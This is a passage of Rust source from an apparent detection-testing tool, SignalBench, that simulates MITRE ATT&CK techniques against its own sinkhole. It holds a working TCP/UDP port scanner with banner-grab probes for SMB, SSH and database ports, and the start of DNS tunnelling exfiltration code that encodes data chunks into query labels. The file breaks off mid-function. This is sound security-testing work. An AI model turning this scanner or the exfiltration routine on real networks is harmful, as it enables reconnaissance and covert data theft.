// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

// SIGNALBENCH - Network Techniques
// Network-based attack simulation techniques
//
// This module contains network-based attacks according to MITRE ATT&CK framework
// Developed by Simon Sigre (simon@gocortex.io)
// Part of the GoCortex.io platform for security testing and validation

use crate::config::TechniqueConfig;
use crate::techniques::{
    AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, SimulationResult, Technique, TechniqueParameter,
};
use async_trait::async_trait;

use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use futures::stream::{self, StreamExt};
use log::{debug, info, warn};
use std::io::Write;
use std::sync::Arc;
use std::time::Instant;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpStream, UdpSocket};
use crate::runner::interrupt::interrupted;
use crate::utils::bounded::Command;
use crate::utils::run_files::{head, param, remove_artifacts, RunFiles};
use tokio::sync::Semaphore;
use tokio::time::{sleep, timeout, Duration};

// Targeted high-value ports for security reconnaissance
// These ports are specifically watched by security products for suspicious access patterns
// Categories: network services, Windows, databases, containers/K8s, message queues, VPN, IoT/industrial
pub const TARGETED_HIGH_VALUE_PORTS: &[u16] = &[
    // Network services
    21, 22, 23, 25, 53, 67, 68, 69, 80, 88, 110, 111, 123, 135, 137, 138, 139, 143, 161, 162, 389,
    443, 445, 464, 500, 514, 515, 520, 623, 631, 636, 873, 902, 912, // Databases
    1433, 1521, 3306, 5432, 6379, 9042, 9200, 9300, 11211, 27017,
    // Remote access (Windows/Linux)
    2222, 3389, 5800, 5900, 5985, 5986, // Container/Kubernetes
    2375, 2376, 2377, 2379, 2380, 2381, 6443, 10250, 10255, 10257, 10259,
    // Web services and proxies
    3000, 3001, 3002, 4200, 5000, 5001, 5601, 6667, 8000, 8001, 8002, 8080, 8081, 8082, 8088, 8443,
    8730, 8888, 9000, 9001, 9090, // Message queues
    5672, 9092, 9093, 1883, 61613, // VPN
    1194, 1701, 1723, 1812, 1813, 4500, // IoT/Industrial
    502, 47808, 5040, // General services
    2049,
];

/// The ports of `ports` a scan of `host` tries: all of them, but never port
/// 22 of the sinkhole, which is its host's own SSH server.  `sinkhole_ip` is
/// the address the scan goes to by default.
async fn ports_to_scan(host: &str, ports: &[u16], sinkhole_ip: &str) -> Vec<u16> {
    let spare = ports.contains(&22)
        && (host == sinkhole_ip || crate::techniques::is_the_sinkhole(host).await);
    ports.iter().copied().filter(|p| !(spare && *p == 22)).collect()
}

const PORT_22_SPARED: &str = "Port    22 - NOT SCANNED: at the sinkhole it is the host's own SSH";

/// For the dry runs of the scans.
const PORT_22_NOTE: &str = "; port 22 of the sinkhole is left out, as it is the host's own SSH";

// Helper function to get service name based on port number
fn get_service_name(port: u16) -> &'static str {
    match port {
        21 => "FTP",
        22 => "SSH",
        23 => "Telnet",
        25 => "SMTP",
        53 => "DNS",
        67 | 68 => "DHCP",
        69 => "TFTP",
        80 => "HTTP",
        88 => "Kerberos",
        110 => "POP3",
        111 => "RPC",
        123 => "NTP",
        135 => "MSRPC",
        137..=139 => "NetBIOS",
        143 => "IMAP",
        161 | 162 => "SNMP",
        389 => "LDAP",
        443 => "HTTPS",
        445 => "SMB",
        464 => "Kerberos-Pwd",
        500 | 4500 => "IPsec",
        502 => "Modbus",
        514 => "Syslog",
        515 => "LPR",
        520 => "RIP",
        623 => "IPMI",
        631 => "CUPS",
        636 => "LDAPS",
        873 => "Rsync",
        902 | 912 => "VMware",
        1194 => "OpenVPN",
        1337 => "LEET/Backdoor",
        1433 => "MSSQL",
        1521 => "Oracle",
        1701 => "L2TP",
        1723 => "PPTP",
        1812 | 1813 => "RADIUS",
        1883 => "MQTT",
        2049 => "NFS",
        2222 => "SSH-Alt",
        2375 | 2376 => "Docker",
        2377 => "Docker-Swarm",
        2379..=2381 => "etcd",
        3000..=3002 => "Dev-Server",
        3306 => "MySQL",
        3389 => "RDP",
        4200 => "Angular",
        4444 => "Metasploit",
        5000 | 5001 => "Dev-Server",
        5040 => "Windows-Autopilot",
        5432 => "PostgreSQL",
        5555 => "Freeciv/Backdoor",
        5601 => "Kibana",
        5672 => "RabbitMQ",
        5800 | 5900 => "VNC",
        5985 | 5986 => "WinRM",
        6379 => "Redis",
        6443 => "K8s-API",
        6667 => "IRC",
        8000..=8002 => "HTTP-Alt",
        8080..=8082 => "HTTP-Proxy",
        8088 => "HTTP-Alt",
        8443 => "HTTPS-Alt",
        8730 => "Graylog",
        8888 => "HTTP-Proxy",
        9000 | 9001 => "HTTP-Alt",
        9042 => "Cassandra",
        9090 => "Prometheus",
        9092 | 9093 => "Kafka",
        9200 | 9300 => "Elasticsearch",
        9999 => "Backdoor",
        10250 | 10255 | 10257 | 10259 => "Kubelet",
        11211 => "Memcached",
        27017 => "MongoDB",
        31337 => "Elite/Backdoor",
        47808 => "BACnet",
        61613 => "ActiveMQ",
        _ => "Unknown",
    }
}

// Helper function to grab banner from an open TCP connection
async fn grab_banner(stream: &mut TcpStream, port: u16) -> Option<String> {
    let mut buffer = vec![0u8; 2048];

    // For some protocols, we need to send a greeting first
    let greeting = match port {
        22 => Some(b"SSH-2.0-SignalBench_1.0\r\n".to_vec()),
        80 | 8080 | 8888 => Some(
            b"GET / HTTP/1.0\r\nHost: localhost\r\nUser-Agent: SignalBench/1.0\r\n\r\n".to_vec(),
        ),
        443 | 8443 => Some(b"GET / HTTP/1.0\r\nHost: localhost\r\n\r\n".to_vec()),
        25 | 587 => Some(b"EHLO signalbench\r\n".to_vec()),
        110 => Some(b"QUIT\r\n".to_vec()),
        3306 => Some(b"\x00".to_vec()),
        5432 => Some(b"\x00\x00\x00\x08\x04\xd2\x16\x2f".to_vec()),
        6379 => Some(b"PING\r\n".to_vec()),
        27017 => Some(b"\x3a\x00\x00\x00\x01\x00\x00\x00".to_vec()),
        // SMB never speaks first, so without a probe this port always
        // returns no banner. Real minimal SMB2 Negotiate Protocol Request
        // (NetBIOS session header + SMB2 header + Negotiate body offering
        // dialects 2.0.2 and 2.1) -- the same probe nmap's smb-protocols
        // script sends.
        445 => Some(vec![
            // NetBIOS Session Service header: session message, length=104
            0x00, 0x00, 0x00, 0x68,
            // SMB2 header (64 bytes)
            0xFE, 0x53, 0x4D, 0x42, // ProtocolId "\xfeSMB"
            0x40, 0x00, // StructureSize = 64
            0x00, 0x00, // CreditCharge
            0x00, 0x00, 0x00, 0x00, // ChannelSequence + Reserved
            0x00, 0x00, // Command = SMB2 NEGOTIATE (0)
            0x01, 0x00, // CreditRequest = 1
            0x00, 0x00, 0x00, 0x00, // Flags
            0x00, 0x00, 0x00, 0x00, // NextCommand
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // MessageId = 0
            0x00, 0x00, 0x00, 0x00, // Reserved (ProcessId)
            0x00, 0x00, 0x00, 0x00, // TreeId
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // SessionId
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Signature (16 bytes)
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            // Negotiate Request body (40 bytes)
            0x24, 0x00, // StructureSize = 36
            0x02, 0x00, // DialectCount = 2
            0x01, 0x00, // SecurityMode = signing enabled
            0x00, 0x00, // Reserved
            0x00, 0x00, 0x00, 0x00, // Capabilities
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // ClientGuid (16 bytes)
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // ClientStartTime
            0x02, 0x02, // Dialect: SMB 2.0.2
            0x10, 0x02, // Dialect: SMB 2.1
        ]),
        _ => None,
    };

    // Send greeting if needed
    if let Some(msg) = greeting {
        match timeout(Duration::from_secs(2), stream.write_all(&msg)).await {
            Ok(Ok(())) => {}
            Ok(Err(e)) => {
                warn!("Failed to send greeting to port {port}: {e}");
                return None;
            }
            Err(_) => return None,
        }
    }

    // Try to read banner with timeout
    match timeout(Duration::from_secs(2), stream.read(&mut buffer)).await {
        Ok(Ok(n)) if n > 0 => {
            // Convert to UTF-8, replacing invalid chars
            let banner = String::from_utf8_lossy(&buffer[..n]).to_string();
            // Only return if we got meaningful data
            if !banner.trim().is_empty() {
                Some(banner)
            } else {
                None
            }
        }
        Ok(Ok(_)) => None, // No data received
        Ok(Err(e)) => {
            debug!("Error reading banner from port {port}: {e}");
            None
        }
        Err(_) => {
            debug!("Banner grab timeout for port {port}");
            None
        }
    }
}

// Helper function to probe UDP port
async fn probe_udp_port(host: &str, port: u16) -> Result<bool, String> {
    let bind_addr = if host.contains(':') {
        "[::]:0" // IPv6
    } else {
        "0.0.0.0:0" // IPv4
    };

    let socket = UdpSocket::bind(bind_addr)
        .await
        .map_err(|e| format!("Failed to bind UDP socket: {e}"))?;

    let target_addr = format!("{host}:{port}");

    // Prepare protocol-specific probe
    let probe = match port {
        53 => b"\x00\x00\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x07example\x03com\x00\x00\x01\x00\x01".to_vec(),
        123 => b"\x1b\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00".to_vec(),
        161 => b"\x30\x26\x02\x01\x00\x04\x06\x70\x75\x62\x6c\x69\x63\xa0\x19\x02\x04\x00\x00\x00\x00\x02\x01\x00\x02\x01\x00\x30\x0b\x30\x09\x06\x05\x2b\x06\x01\x02\x01\x05\x00".to_vec(),
        514 => b"<14>SignalBench test message\n".to_vec(),
        _ => b"SignalBench UDP probe\n".to_vec(),
    };

    // Send probe
    match timeout(Duration::from_secs(1), socket.send_to(&probe, &target_addr)).await {
        Ok(Ok(_)) => {
            // Try to receive response
            let mut buf = vec![0u8; 1024];
            match timeout(Duration::from_secs(1), socket.recv_from(&mut buf)).await {
                Ok(Ok(_)) => Ok(true),
                _ => Ok(false),
            }
        }
        _ => Ok(false),
    }
}

// ======================================
// T1046 - Network Service Discovery
// ======================================
#[allow(dead_code)]
pub struct NetworkServiceDiscovery {}

#[async_trait]
impl AttackTechnique for NetworkServiceDiscovery {
    fn info(&self) -> Technique {
        Technique {
            id: "T1046".to_string(),
            name: "Network Service Discovery".to_string(),
            description: "Performs comprehensive network service discovery using TCP/UDP connection attempts and enhanced banner grabbing. Phase 1: Sequential scan of common ports (1-1024) plus backdoor ports (1337, 4444, 31337). Phase 2: Targeted scan of 100+ high-value ports including databases (MySQL, PostgreSQL, MongoDB, Redis, Cassandra, Elasticsearch), container APIs (Docker, Kubernetes, etcd), message queues (RabbitMQ, Kafka, MQTT), VPN endpoints (OpenVPN, IPsec, L2TP), and IoT/industrial protocols (Modbus, BACnet). Includes protocol-specific probes for SSH, HTTP, MySQL, PostgreSQL, Redis, MongoDB, and more. This generates high volume network traffic designed to trigger XDR/EDR detection.".to_string(),
            category: "DISCOVERY".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "target_hosts".to_string(),
                    description: "Target hosts to scan (comma-separated IPs). Resolved at runtime from sinkhole.signalbench.sigre.xyz (fallback 198.135.184.22) when not overridden.".to_string(),
                    required: true,
                    default: None,
                },
                TechniqueParameter {
                    name: "ports".to_string(),
                    description: "Ports to scan (e.g., 22,80,443 or 1-1024). Default is comprehensive scan of 1-1024 plus backdoor ports.".to_string(),
                    required: true,
                    default: Some("1-1024,1337,4444,5555,8443,8888,9999,31337".to_string()),
                },
                TechniqueParameter {
                    name: "enable_udp".to_string(),
                    description: "Enable UDP scanning on ports 53,123,161,514 (true/false)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "enable_targeted".to_string(),
                    description: "Enable targeted high-value port scan (100+ ports: databases, containers, VPN, IoT)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "output_file".to_string(),
                    description: "Path to save scan results".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_port_scan_results.txt".to_string()),
                },
            ],
            detection: "Network monitoring and XDR/EDR tools can detect port scanning activity via high connection rate, multiple TCP/UDP probes, and suspicious port access patterns. Targeted port scan triggers alerts for database access (3306, 5432, 27017), container API access (2375, 10250, 6443), VPN endpoints (1194, 500), and industrial protocols (502, 47808).".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let technique_info = self.info();
            let scan_start = Instant::now();

            // Resolve sinkhole at startup for dynamic target selection
            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;

            // Get parameters from config or use defaults
            let target_hosts = config
                .parameters
                .get("target_hosts")
                .cloned()
                .unwrap_or_else(|| sinkhole_ip.clone());
            // Derive fallback from effective target so explicit target overrides are honoured
            let is_fallback = target_hosts == crate::techniques::SINKHOLE_IP_FALLBACK;
            // Shorter TCP connect timeout in fallback mode: sinkhole drops non-C2 traffic so
            // the full 2 s wait per port generates excessive delay when scanning 1000+ ports.
            let tcp_timeout = if is_fallback {
                Duration::from_secs(1)
            } else {
                Duration::from_secs(2)
            };
            let ports = config
                .parameters
                .get("ports")
                .unwrap_or(&"21,22,23,25,53,80,110,135,139,143,443,445,993,995,1433,1723,3306,3389,4444,5900,8080,8443,8888,9200,31337".to_string())
                .clone();
            let enable_udp = config
                .parameters
                .get("enable_udp")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";
            let enable_targeted = config
                .parameters
                .get("enable_targeted")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";
            const DEFAULT_OUTPUT: &str = "/tmp/signalbench_port_scan_results.txt";
            let requested_output = param(config, "output_file");

            if dry_run {
                let udp_msg = if enable_udp { " with UDP scanning" } else { "" };
                let targeted_msg = if enable_targeted {
                    " plus targeted high-value ports"
                } else {
                    ""
                };
                return Ok(SimulationResult {
                    technique_id: technique_info.id,
                    success: true,
                    message: format!("Would perform comprehensive TCP{udp_msg} port scanning on {target_hosts} (resolved sinkhole.signalbench.sigre.xyz, fallback 198.135.184.22) for ports {ports}{targeted_msg}; on fallback, traffic is unidirectional (send-only){PORT_22_NOTE}"),
                    artifacts: vec![requested_output.unwrap_or_else(|| DEFAULT_OUTPUT.to_string())],
                    cleanup_required: true,
                });
            }

            // Parse target hosts (comma-separated values)
            let hosts: Vec<String> = target_hosts
                .split(',')
                .map(|s| s.trim().to_string())
                .collect();

            // Parse ports (ranges like "1-1024" or single ports like "80,443")
            let mut port_list = Vec::new();
            for port_spec in ports.split(',') {
                let trimmed = port_spec.trim();
                if trimmed.contains('-') {
                    let range: Vec<&str> = trimmed.split('-').collect();
                    if range.len() == 2 {
                        if let (Ok(start), Ok(end)) =
                            (range[0].parse::<u16>(), range[1].parse::<u16>())
                        {
                            // Allow full range for comprehensive scanning
                            for port in start..=end {
                                port_list.push(port);
                            }
                        }
                    }
                } else if let Ok(port) = trimmed.parse::<u16>() {
                    port_list.push(port);
                }
            }

            // Define UDP ports to scan if enabled
            let udp_ports: Vec<u16> = if enable_udp {
                vec![53, 123, 161, 514]
            } else {
                vec![]
            };

            // Create output file (owner-only, new)
            let mut run = RunFiles::new();
            let (output_file, mut file) = run.log(requested_output.as_deref(), DEFAULT_OUTPUT)?;

            writeln!(
                file,
                "# SignalBench Network Service Discovery - REAL TCP/UDP Scanning"
            )
            .unwrap();
            writeln!(file, "# MITRE ATT&CK Technique: T1046").unwrap();
            writeln!(file, "# Target hosts: {target_hosts}").unwrap();
            writeln!(
                file,
                "# TCP ports to scan: {ports} ({} total ports)",
                port_list.len()
            )
            .unwrap();
            if enable_udp {
                writeln!(file, "# UDP ports to scan: 53, 123, 161, 514").unwrap();
            }
            writeln!(
                file,
                "# Banner grab buffer: 2048 bytes with protocol-specific probes"
            )
            .unwrap();
            writeln!(file, "# Scan started: {}", chrono::Local::now()).unwrap();
            writeln!(
                file,
                "# WARNING: This performs comprehensive TCP/UDP connection attempts"
            )
            .unwrap();
            writeln!(
                file,
                "# WARNING: Designed to generate high volume traffic for XDR/EDR detection"
            )
            .unwrap();
            writeln!(
                file,
                "# ========================================================"
            )
            .unwrap();

            let mut total_ports_scanned = 0;
            let mut total_open_ports = 0;
            let mut total_banners_grabbed = 0;
            let mut total_udp_probes = 0;
            let mut total_udp_responses = 0;

            // Perform real TCP scanning on all targets
            for host in &hosts {
                writeln!(file, "\n[*] Scanning host: {host}").unwrap();
                let scanned = ports_to_scan(host, &port_list, &sinkhole_ip).await;
                if scanned.len() < port_list.len() {
                    writeln!(file, "{PORT_22_SPARED}").unwrap();
                }
                writeln!(file, "[*] {} ports to scan", scanned.len()).unwrap();

                for port in &scanned {
                    if interrupted() {
                        break;
                    }
                    total_ports_scanned += 1;
                    let addr = format!("{host}:{port}");

                    // Attempt real TCP connection with 2 second timeout
                    match timeout(tcp_timeout, TcpStream::connect(&addr)).await {
                        Ok(Ok(mut stream)) => {
                            // Port is OPEN
                            total_open_ports += 1;
                            let service_name = get_service_name(*port);

                            writeln!(file, "\nPort {port:5} - OPEN - {service_name}").unwrap();
                            info!("Port {port} on {host} is OPEN - attempting banner grab");

                            // Attempt banner grabbing
                            let banner = grab_banner(&mut stream, *port).await;

                            if let Some(banner_text) = banner {
                                total_banners_grabbed += 1;
                                writeln!(file, "  Banner: {}", banner_text.trim()).unwrap();
                                debug!("Grabbed banner from {host}:{port}: {}", banner_text.trim());
                            } else {
                                writeln!(file, "  Banner: <no banner received>").unwrap();
                            }
                        }
                        Ok(Err(e)) => {
                            // Connection refused or other error - port is CLOSED
                            writeln!(file, "Port {port:5} - CLOSED - {e}").unwrap();
                            debug!("Port {port} on {host} is CLOSED: {e}");
                        }
                        Err(_) => {
                            // Timeout - port is likely FILTERED or CLOSED
                            writeln!(file, "Port {port:5} - FILTERED/TIMEOUT").unwrap();
                            debug!("Port {port} on {host} timed out");
                        }
                    }

                    // Small delay to avoid overwhelming the target
                    sleep(Duration::from_millis(10)).await;
                }

                writeln!(file, "\n[*] TCP scan complete for {host}").unwrap();

                // Perform UDP scanning if enabled
                if !udp_ports.is_empty() {
                    writeln!(file, "\n[*] Starting UDP scan on {host}").unwrap();
                    writeln!(file, "[*] UDP ports to probe: {udp_ports:?}").unwrap();
                    writeln!(file, "[*] Note: UDP scanning is less reliable (no responses may not mean closed)").unwrap();

                    for port in &udp_ports {
                        total_udp_probes += 1;
                        let service_name = get_service_name(*port);

                        writeln!(file, "\nUDP Port {port:5} - {service_name}").unwrap();
                        info!("Probing UDP port {port} on {host}");

                        match probe_udp_port(host, *port).await {
                            Ok(true) => {
                                total_udp_responses += 1;
                                writeln!(file, "  Status: RESPONSE RECEIVED (likely open)")
                                    .unwrap();
                                info!("UDP port {port} on {host} responded");
                            }
                            Ok(false) => {
                                writeln!(file, "  Status: NO RESPONSE (open/filtered/closed)")
                                    .unwrap();
                                debug!("UDP port {port} on {host} did not respond");
                            }
                            Err(e) => {
                                writeln!(file, "  Status: ERROR - {e}").unwrap();
                                if is_fallback {
                                    debug!("UDP probe error on {host}:{port}: {e}");
                                } else {
                                    warn!("UDP probe error on {host}:{port}: {e}");
                                }
                            }
                        }

                        // Small delay between UDP probes
                        sleep(Duration::from_millis(50)).await;
                    }

                    writeln!(file, "\n[*] UDP scan complete for {host}").unwrap();
                }
            }

            // Phase 2: Targeted high-value port scan
            let mut targeted_ports_scanned = 0;
            let mut targeted_open_ports = 0;
            let mut targeted_banners_grabbed = 0;

            if enable_targeted {
                writeln!(
                    file,
                    "\n========================================================"
                )
                .unwrap();
                writeln!(file, "# PHASE 2: TARGETED HIGH-VALUE PORT SCAN").unwrap();
                writeln!(
                    file,
                    "# {} high-value ports: databases, containers, VPN, IoT",
                    TARGETED_HIGH_VALUE_PORTS.len()
                )
                .unwrap();
                writeln!(
                    file,
                    "========================================================"
                )
                .unwrap();

                info!(
                    "[T1046] Starting targeted high-value port scan ({} ports)",
                    TARGETED_HIGH_VALUE_PORTS.len()
                );
                println!(
                    "[T1046] Phase 2: Scanning {} targeted high-value ports...",
                    TARGETED_HIGH_VALUE_PORTS.len()
                );

                for host in &hosts {
                    writeln!(file, "\n[*] Targeted scan on host: {host}").unwrap();

                    for port in &ports_to_scan(host, TARGETED_HIGH_VALUE_PORTS, &sinkhole_ip).await {
                        // Skip if already scanned in sequential phase
                        if interrupted() {
                            break;
                        }
                        if port_list.contains(port) {
                            debug!("[T1046-TARGETED] Skipping port {port} (already scanned in Phase 1)");
                            continue;
                        }

                        targeted_ports_scanned += 1;
                        let addr = format!("{host}:{port}");
                        let service_name = get_service_name(*port);

                        debug!("[T1046-TARGETED] Scanning {addr} ({service_name})");

                        match timeout(tcp_timeout, TcpStream::connect(&addr)).await {
                            Ok(Ok(mut stream)) => {
                                targeted_open_ports += 1;
                                writeln!(
                                    file,
                                    "\nPort {port:5} - OPEN - {service_name} [HIGH-VALUE]"
                                )
                                .unwrap();
                                info!("[T1046-TARGETED] Port {port} on {host} is OPEN ({service_name})");

                                let banner = grab_banner(&mut stream, *port).await;
                                if let Some(banner_text) = banner {
                                    targeted_banners_grabbed += 1;
                                    writeln!(file, "  Banner: {}", banner_text.trim()).unwrap();
                                } else {
                                    writeln!(file, "  Banner: <no banner received>").unwrap();
                                }
                            }
                            Ok(Err(e)) => {
                                writeln!(file, "Port {port:5} - CLOSED - {service_name} - {e}")
                                    .unwrap();
                                debug!("[T1046-TARGETED] Port {port} on {host} CLOSED: {e}");
                            }
                            Err(_) => {
                                writeln!(file, "Port {port:5} - FILTERED - {service_name}")
                                    .unwrap();
                                debug!("[T1046-TARGETED] Port {port} on {host} FILTERED/TIMEOUT");
                            }
                        }

                        sleep(Duration::from_millis(10)).await;
                    }

                    writeln!(file, "\n[*] Targeted scan complete for {host}").unwrap();
                }

                info!(
                    "[T1046-TARGETED] Targeted scan complete: {} ports, {} open, {} banners",
                    targeted_ports_scanned, targeted_open_ports, targeted_banners_grabbed
                );
            }

            let scan_duration = scan_start.elapsed();
            let total_connections = total_ports_scanned + total_udp_probes + targeted_ports_scanned;

            writeln!(
                file,
                "\n========================================================"
            )
            .unwrap();
            writeln!(file, "# SCAN SUMMARY").unwrap();
            writeln!(
                file,
                "# Phase 1 - Sequential TCP ports scanned: {total_ports_scanned}"
            )
            .unwrap();
            writeln!(file, "# Phase 1 - Open TCP ports found: {total_open_ports}").unwrap();
            writeln!(file, "# Phase 1 - Banners grabbed: {total_banners_grabbed}").unwrap();
            if enable_udp {
                writeln!(file, "# UDP probes sent: {total_udp_probes}").unwrap();
                writeln!(file, "# UDP responses received: {total_udp_responses}").unwrap();
            }
            if enable_targeted {
                writeln!(
                    file,
                    "# Phase 2 - Targeted ports scanned: {targeted_ports_scanned}"
                )
                .unwrap();
                writeln!(
                    file,
                    "# Phase 2 - Targeted ports open: {targeted_open_ports}"
                )
                .unwrap();
                writeln!(
                    file,
                    "# Phase 2 - Targeted banners grabbed: {targeted_banners_grabbed}"
                )
                .unwrap();
            }
            writeln!(file, "# Total network connections: {total_connections}").unwrap();
            writeln!(file, "# Scan duration: {:.2}s", scan_duration.as_secs_f64()).unwrap();
            writeln!(
                file,
                "# Connection rate: {:.2} conn/sec",
                total_connections as f64 / scan_duration.as_secs_f64()
            )
            .unwrap();
            writeln!(file, "# Scan completed: {}", chrono::Local::now()).unwrap();
            writeln!(
                file,
                "========================================================"
            )
            .unwrap();

            drop(file);

            let summary = if enable_targeted {
                format!(
                    "Two-phase scan: Phase 1: {} TCP ({} open), Phase 2: {} targeted ({} open), {} UDP, {} total, {:.2} conn/sec in {:.2}s",
                    total_ports_scanned, total_open_ports,
                    targeted_ports_scanned, targeted_open_ports,
                    total_udp_probes,
                    total_connections,
                    total_connections as f64 / scan_duration.as_secs_f64(),
                    scan_duration.as_secs_f64()
                )
            } else if enable_udp {
                format!(
                    "Comprehensive TCP/UDP scan completed: {} TCP ports scanned ({} open, {} banners), {} UDP probes ({} responses), {:.2} conn/sec in {:.2}s",
                    total_ports_scanned, total_open_ports, total_banners_grabbed,
                    total_udp_probes, total_udp_responses,
                    total_connections as f64 / scan_duration.as_secs_f64(),
                    scan_duration.as_secs_f64()
                )
            } else {
                format!(
                    "Comprehensive TCP scan completed: {} ports scanned, {} open, {} banners grabbed, {:.2} conn/sec in {:.2}s",
                    total_ports_scanned, total_open_ports, total_banners_grabbed,
                    total_ports_scanned as f64 / scan_duration.as_secs_f64(),
                    scan_duration.as_secs_f64()
                )
            };

            info!("{summary}");
            println!("\n[T1046] {summary}");
            println!(
                "[T1046] Scanned {} hosts across {} interfaces",
                hosts.len(),
                if hosts.len() > 1 {
                    "multiple"
                } else {
                    "single"
                }
            );
            println!("[T1046] Detailed results saved to: {output_file}");

            Ok(SimulationResult {
                technique_id: technique_info.id,
                success: true,
                message: summary,
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { remove_artifacts(artifacts) })
    }
}

// ======================================
// T1048 - Exfiltration Over Alternative Protocol
// ======================================

const T1048_SINKHOLE_LOOKUP_DOMAIN: &str = "sinkhole.signalbench.sigre.xyz";
const T1048_SAFE_TEST_IP_FALLBACK: &str = "198.135.184.22";
// Deterministic chunk count for the fixed sample payload (split_whitespace token count).
// Update this constant if the sample data written to the exfil file changes.
const T1048_DNS_CHUNK_ESTIMATE: usize = 62;

/// Resolves the T1048 sinkhole IP via the authoritative lookup domain.
/// Honours /etc/hosts and /etc/resolv.conf identically to getaddrinfo(3).
/// Falls back to T1048_SAFE_TEST_IP_FALLBACK on any error so DNS is never
/// a hard dependency for technique execution.
/// A DNS query packet (RD set, one question, class IN) for `qname`; None
/// when a label is empty or longer than 63 bytes or the name exceeds 253.
pub fn build_dns_query(txid: u16, qname: &str, qtype: u16) -> Option<Vec<u8>> {
    let name = qname.trim_end_matches('.');
    if name.is_empty() || name.len() > 253 {
        return None;
    }
    let mut pkt = Vec::with_capacity(32 + name.len());
    pkt.extend_from_slice(&txid.to_be_bytes());
    pkt.extend_from_slice(&[0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
    for label in name.split('.') {
        if label.is_empty() || label.len() > 63 {
            return None;
        }
        pkt.push(label.len() as u8);
        pkt.extend_from_slice(label.as_bytes());
    }
    pkt.push(0);
    pkt.extend_from_slice(&qtype.to_be_bytes());
    pkt.extend_from_slice(&[0x00, 0x01]);
    Some(pkt)
}

/// The T1048 exfil label for one chunk: URL-safe base64 without padding
/// (valid DNS label bytes), lowercased and cut to 30 characters as before.
pub fn t1048_dns_label(chunk: &str) -> String {
    use base64::engine::general_purpose::URL_SAFE_NO_PAD;
    let encoded = URL_SAFE_NO_PAD.encode(chunk).to_lowercase();
    encoded.chars().take(30).collect()
}

/// One T1048 DNS exfil query sent natively (val110 PE-01/net-02: it shelled
/// out to dig, so a host without dig sent nothing and reported success).
#[derive(Debug)]
pub struct DnsExfilQuery {
    pub qname: String,
    /// Ok(true) answered, Ok(false) sent but unanswered, Err(send error)
    pub outcome: Result<bool, String>,
}

/// Send one A query per chunk to `server` over UDP, waiting up to
/// `reply_wait` for each answer.
pub async fn send_dns_exfil_queries(
    chunks: &[&str],
    zone: &str,
    server: std::net::SocketAddr,
    reply_wait: Duration,
    pace: Duration,
) -> Vec<DnsExfilQuery> {
    let bind = if server.is_ipv4() { "0.0.0.0:0" } else { "[::]:0" };
    let sock = match UdpSocket::bind(bind).await {
        Ok(s) => s,
        Err(e) => {
            return chunks
                .iter()
                .map(|c| DnsExfilQuery {
                    qname: format!("{}.{zone}", t1048_dns_label(c)),
                    outcome: Err(format!("UDP socket: {e}")),
                })
                .collect()
        }
    };
    let mut out = Vec::with_capacity(chunks.len());
    for (i, chunk) in chunks.iter().enumerate() {
        let qname = format!("{}.{zone}", t1048_dns_label(chunk));
        let txid = rand::random::<u16>();
        let outcome = match build_dns_query(txid, &qname, 1) {
            None => Err("query name is not a valid DNS name".to_string()),
            Some(pkt) => match sock.send_to(&pkt, server).await {
                Err(e) => Err(e.to_string()),
                Ok(_) => {
                    let mut buf = [0u8; 512];
                    let answered = matches!(
                        timeout(reply_wait, sock.recv_from(&mut buf)).await,
                        Ok(Ok((n, _))) if n >= 2 && buf[..2] == txid.to_be_bytes()
                    );
                    Ok(answered)
                }
            },
        };
        out.push(DnsExfilQuery { qname, outcome });
        if i + 1 < chunks.len() {
            sleep(pace).await;
        }
    }
    out
}

/// T1048's status for a protocol run that sent `sent` of `total`.
pub fn exfil_outcome(protocol: &str, sent: usize, total: usize, last_error: Option<&str>) -> (bool, Option<String>) {
    if total > 0 && sent == 0 {
        (
            false,
            Some(format!(
                "Exfiltration over {protocol} sent 0 of {total} chunks: {}",
                last_error.unwrap_or("nothing could be sent")
            )),
        )
    } else if sent < total {
        (true, Some(format!("[PARTIAL] Exfiltration over {protocol} sent {sent} of {total} chunks")))
    } else {
        (true, None)
    }
}

/// Whether ping sent its packet: it says so in its statistics, whatever came
/// back (it exits 1 for a packet nobody answered, and BusyBox's also for a
/// host it could not find).  Else why not.
fn ping_sent(result: &std::io::Result<std::process::Output>) -> Result<(), String> {
    let output = match result {
        Ok(output) => output,
        Err(e) => return Err(format!("ping: {e}")),
    };
    if output.status.success() || String::from_utf8_lossy(&output.stdout).contains("1 packets transmitted") {
        return Ok(());
    }
